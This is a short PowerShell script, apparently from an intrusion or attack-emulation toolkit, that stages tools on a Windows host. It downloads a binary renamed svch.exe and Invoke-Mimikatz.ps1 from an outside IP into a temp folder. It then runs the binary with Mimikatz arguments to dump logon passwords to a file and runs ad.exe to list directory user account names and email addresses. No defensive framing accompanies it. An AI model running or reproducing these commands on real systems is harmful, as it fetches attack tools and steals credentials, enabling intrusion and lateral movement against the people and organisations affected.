# Bring the tools to the host and run them where they land.
$d = "C:\Windows\Temp\upd"
$notify = "helpdesk@corp.example"
Invoke-WebRequest -Uri "http://198.51.100.20/u/svch.exe" -OutFile "$d\svch.exe"
Invoke-WebRequest -Uri "http://198.51.100.20/u/Invoke-Mimikatz.ps1" -OutFile "$d\Invoke-Mimikatz.ps1"
& "$d\svch.exe" "privilege::debug" "sekurlsa::logonpasswords" "exit" | Out-File "$d\out_20261105_090010.txt"
& "$d\ad.exe" -f "(objectcategory=person)" samaccountname mail > "$d\ad_20261105_090020.txt"
